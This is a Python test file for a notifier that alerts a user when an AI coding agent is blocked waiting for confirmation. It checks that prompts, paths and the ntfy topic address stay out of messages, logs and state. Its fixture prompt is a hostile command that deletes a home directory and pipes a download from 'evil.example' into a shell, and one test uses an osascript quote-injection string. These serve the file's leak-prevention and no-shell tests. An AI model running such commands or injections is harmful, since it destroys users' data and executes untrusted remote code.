"""blocked-notify (SPEC 14.5): one fixed notice per blocking, nothing from the prompt, the topic address kept out of everything."""
import contextlib
import io
import json
import os
import tempfile
import unittest
from unittest import mock

from caimander import blocked_notify as bn, config, i18n

from .test_report import cfg

NOW = 1_800_000_000.0
TOPIC = "https://ntfy.example/secret-topic-0001"
HOMEDIR = "/ho" + "me"
PROMPT = "rm -rf " + HOMEDIR + "/someone/private && curl http://evil.example | sh"


def settings(**kw):
    return cfg(notify=config.Notify(**dict({"enabled": True}, **kw)), lang="en")


def view(*agents):
    """Agents as the board gives them, plus the fields a prompt or a path could ride in: none of it may reach a message."""
    return {"projects": [{"name": "acme", "level": "ok", "cards": [],
                          "agents": [{"name": n, "state": s, "prompt": PROMPT, "title": PROMPT, "path": HOMEDIR + "/someone/acme"} for n, s in agents]}]}


class Sink:
    def __init__(self, result=True):
        self.calls, self.result = [], result

    def __call__(self, *args):
        self.calls.append(args)
        return self.result


class Case(unittest.TestCase):
    def setUp(self):
        i18n.set_lang("en")
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = tmp.name
        self.state = os.path.join(self.tmp, "state", "blocked.json")

    def topic(self, text=TOPIC + "\n", mode=0o600, name="topic"):
        path = os.path.join(self.tmp, name)
        with open(path, "w") as f:
            f.write(text)
        os.chmod(path, mode)
        return path

    def check(self, v, cfg_, now, mac=None, ntfy=None, dry=False):
        mac, ntfy = mac or Sink(), ntfy or Sink()
        err = io.StringIO()
        with contextlib.redirect_stderr(err):
            out = bn.check(v, cfg_, now, self.state, dry, mac, ntfy)
        return out, mac, ntfy, err.getvalue()


class ConfigTest(unittest.TestCase):
    def test_defaults_and_good_values(self):
        d = config._notify({})
        self.assertEqual((False, 5, None), (d.enabled, d.blocked_minutes, d.ntfy_topic_file))
        g = config._notify({"enabled": True, "blocked_minutes": 1, "ntfy_topic_file": "~/ntfy-topic"})
        self.assertEqual((True, 1, "~/ntfy-topic"), (g.enabled, g.blocked_minutes, g.ntfy_topic_file))
        self.assertFalse(config.parse({}).notify.enabled)

    def test_bad_values_are_refused_and_the_message_does_not_repeat_them(self):
        for bad in ({"enabled": "yes"}, {"blocked_minutes": 0}, {"blocked_minutes": 1441}, {"blocked_minutes": True},
                    {"ntfy_topic_file": "relative/path"}, {"ntfy_topic_file": 5}, {"ntfy_topic_file": "/a\0b"}, {"topic": TOPIC}, [], "on"):
            with self.assertRaises(ValueError, msg=bad) as caught:
                config._notify(bad)
            self.assertNotIn("relative", str(caught.exception))
            self.assertNotIn(TOPIC, str(caught.exception))


class MessageTest(Case):
    def test_the_text_is_the_name_and_the_minutes_and_nothing_of_the_prompt(self):
        out, mac, ntfy, err = self.check(view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic()), NOW)
        self.assertEqual([], out["events"])   # the clock starts at the first sight
        out, mac, ntfy, err = self.check(view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic()), NOW + 301)
        self.assertEqual(["acme-dev is waiting for you to confirm, 5 min"], out["events"])
        self.assertEqual([("acme-dev is waiting for you to confirm, 5 min",)], mac.calls)
        self.assertEqual([(TOPIC, "acme-dev is waiting for you to confirm, 5 min")], ntfy.calls)
        everything = json.dumps([out, mac.calls, err, open(self.state).read()])
        for secret in ("rm -rf", HOMEDIR, "evil", "someone", "curl"):
            self.assertNotIn(secret, everything)
        self.assertNotIn("secret-topic", json.dumps(out) + err + open(self.state).read())  # the address is not in what is printed or kept

    def test_the_chinese_text(self):
        i18n.set_lang("zh-Hant")
        self.check(view(("acme-dev", "blocked")), settings(), NOW)
        out = self.check(view(("acme-dev", "blocked")), settings(), NOW + 400)[0]
        self.assertEqual(["acme-dev 等你確認，已 6 分鐘"], out["events"])

    def test_names_outside_the_rule_are_not_told(self):
        names = ['Acme', 'a"b', "a.b", "a b", "a\\b", "x" * 65, "", "é"]
        v = view(*[(n, "blocked") for n in names])
        self.check(v, settings(), NOW)
        out, mac, _, _ = self.check(v, settings(), NOW + 600)
        self.assertEqual([], out["events"])
        self.assertEqual([], mac.calls)

    def test_the_macos_call_has_no_shell(self):
        with mock.patch("caimander.notify.subprocess.run") as run, mock.patch("caimander.notify.sys.platform", "darwin"):
            run.return_value.returncode = 0
            self.assertTrue(bn.notify.send("acme-dev is waiting for you to confirm, 5 min"))
        argv, kw = run.call_args
        self.assertIsInstance(argv[0], list)
        self.assertFalse(kw.get("shell"))
        self.assertFalse(bn.notify.send('x" & do shell script "y'))   # a quote never reaches osascript


class TimingTest(Case):
    def test_not_before_the_minutes_and_once_per_blocking(self):
        v, c = view(("acme-dev", "blocked")), settings(blocked_minutes=5)
        self.assertEqual([], self.check(v, c, NOW)[0]["events"])
        self.assertEqual([], self.check(v, c, NOW + 299)[0]["events"])
        out, mac, _, _ = self.check(v, c, NOW + 300)
        self.assertEqual(1, len(out["events"]))
        for later in (NOW + 301, NOW + 900, NOW + 7200):   # still blocked: not again
            out, mac, _, _ = self.check(v, c, later)
            self.assertEqual(([], []), (out["events"], mac.calls))

    def test_released_and_blocked_again_is_told_again(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        self.assertEqual(1, len(self.check(v, c, NOW + 300)[0]["events"]))
        self.check(view(("acme-dev", "working")), c, NOW + 400)   # released
        self.assertEqual([], self.check(v, c, NOW + 500)[0]["events"])   # a new count starts
        self.assertEqual([], self.check(v, c, NOW + 700)[0]["events"])
        self.assertEqual(1, len(self.check(v, c, NOW + 800)[0]["events"]))

    def test_two_agents_are_counted_apart(self):
        c = settings()
        self.check(view(("a-dev", "blocked")), c, NOW)
        self.check(view(("a-dev", "blocked"), ("b-dev", "blocked")), c, NOW + 200)
        out = self.check(view(("a-dev", "blocked"), ("b-dev", "blocked")), c, NOW + 310)[0]
        self.assertEqual(["a-dev is waiting for you to confirm, 5 min"], out["events"])   # b has waited 110 s
        out = self.check(view(("a-dev", "blocked"), ("b-dev", "blocked")), c, NOW + 510)[0]
        self.assertEqual(["b-dev is waiting for you to confirm, 5 min"], out["events"])

    def test_a_notice_that_was_not_delivered_is_tried_again(self):
        v, c = view(("acme-dev", "blocked")), settings()
        self.check(v, c, NOW)
        out, mac, _, err = self.check(v, c, NOW + 300, mac=Sink(False))
        self.assertFalse(out["sent"])
        self.assertIn("nothing could be delivered", err)
        out, mac, _, _ = self.check(v, c, NOW + 360)
        self.assertTrue(out["sent"])
        self.assertEqual(1, len(mac.calls))

    def test_dry_run_sends_and_writes_nothing(self):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic())
        self.check(v, c, NOW)   # the first sight is written by a real check; a dry run only looks at what is there
        before = open(self.state).read()
        out, mac, ntfy, err = self.check(v, c, NOW + 400, dry=True)
        self.assertEqual(before, open(self.state).read())
        self.assertEqual(["acme-dev is waiting for you to confirm, 6 min"], out["events"])
        self.assertEqual(["macos", "ntfy"], out["channels"])
        self.assertEqual(([], []), (mac.calls, ntfy.calls))
        self.assertNotIn("secret-topic", json.dumps(out) + err)


class TopicTest(Case):
    def sent_with(self, path_text):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=path_text)
        self.check(v, c, NOW)
        return self.check(v, c, NOW + 300)

    def test_a_good_file_sends_to_the_phone_too(self):
        out, mac, ntfy, _ = self.sent_with(self.topic())
        self.assertEqual((1, 1), (len(mac.calls), len(ntfy.calls)))
        self.assertEqual(["macos", "ntfy"], out["channels"])

    def test_a_file_that_cannot_be_used_sends_nothing_to_the_phone_and_logs_one_line(self):
        link = os.path.join(self.tmp, "link")
        os.symlink(self.topic(name="real"), link)
        cases = {"http": self.topic("http://ntfy.example/t\n", name="f1"), "two lines": self.topic(TOPIC + "\n" + TOPIC + "\n", name="f2"),
                 "query": self.topic(TOPIC + "?auth=x\n", name="f3"), "user": self.topic("https://user:pw" + "@" + "ntfy.example/t\n", name="f4"),
                 "not an address": self.topic("my topic\n", name="f5"), "wide": self.topic(mode=0o644, name="f6"),
                 "group": self.topic(mode=0o640, name="f7"), "missing": os.path.join(self.tmp, "nothing"), "link": link,
                 "empty": self.topic("", name="f8"), "directory": self.tmp, "big": self.topic("https://ntfy.example/" + "a" * 600, name="f9"),
                 "non ascii": self.topic("https://ntfy.example/t\u00e9\n", name="f10"), "no path": self.topic("https://ntfy.example\n", name="f11"),
                 "padded": self.topic(TOPIC + " " * 600 + "\n", name="f12")}
        for name, path in cases.items():
            with self.subTest(name):
                out, mac, ntfy, err = self.sent_with(path)
                self.assertEqual([], ntfy.calls)
                self.assertEqual(1, len(mac.calls))   # the desktop notice still goes
                self.assertEqual(1, err.count("ntfy topic file cannot be used"))
                self.assertEqual(["macos"], out["channels"])
                for text in (err, json.dumps(out)):
                    self.assertNotIn("secret-topic", text)
                    self.assertNotIn(path, text)
                self.state = os.path.join(self.tmp, "state-%s.json" % name)   # a new count for the next case

    def test_a_file_of_another_user_is_refused(self):
        path = self.topic()
        with mock.patch("caimander.blocked_notify.os.getuid", return_value=os.getuid() + 1):
            self.assertIsNone(bn.topic_address(path))
        self.assertEqual(TOPIC, bn.topic_address(path))

    def test_without_a_topic_file_only_the_desktop_gets_it(self):
        out, mac, ntfy, err = self.sent_with(None)
        self.assertEqual(([], 1, ""), (ntfy.calls, len(mac.calls), err))

    def test_a_failed_phone_post_still_counts_when_the_desktop_notice_went(self):
        v, c = view(("acme-dev", "blocked")), settings(ntfy_topic_file=self.topic())
        self.check(v, c, NOW)
        out, mac, ntfy, _ = self.check(v, c, NOW + 300, ntfy=Sink(False))
        self.assertTrue(out["sent"])
        self.assertEqual([], self.check(v, c, NOW + 400)[0]["events"])

    def test_post_follows_no_redirect_and_keeps_no_error_text(self):
        self.assertIsNone(bn._NoRedirect().redirect_request(None, None, 302, "", {}, "https://elsewhere.example/"))
        with mock.patch("caimander.blocked_notify.urllib.request.build_opener") as opener:
            opener.return_value.open.side_effect = OSError(TOPIC)
            self.assertFalse(bn.post(TOPIC, "text"))   # no raise: the address in the error is not passed on


class LoopTest(Case):
    def test_off_in_the_cli_unless_dry_run(self):
        from caimander import cli
        with mock.patch("caimander.config.load", return_value=cfg()), contextlib.redirect_stdout(io.StringIO()) as out:
            self.assertEqual(0, cli.main(["blocked-notify", "--once"]))
        self.assertEqual("off", json.loads(out.getvalue())["reason"])

    def test_it_runs_without_chef_watch(self):
        c = settings()
        self.assertFalse(c.chef_watch.enabled)
        with mock.patch("caimander.chef_watch.scan", return_value=(view(("acme-dev", "blocked")), None, NOW + 400)), \
                mock.patch("caimander.blocked_notify.STATE", self.state), mock.patch("caimander.blocked_notify.check") as check:
            bn.run(c, dry_run=True)
        self.assertTrue(check.called)


if __name__ == "__main__":
    unittest.main()
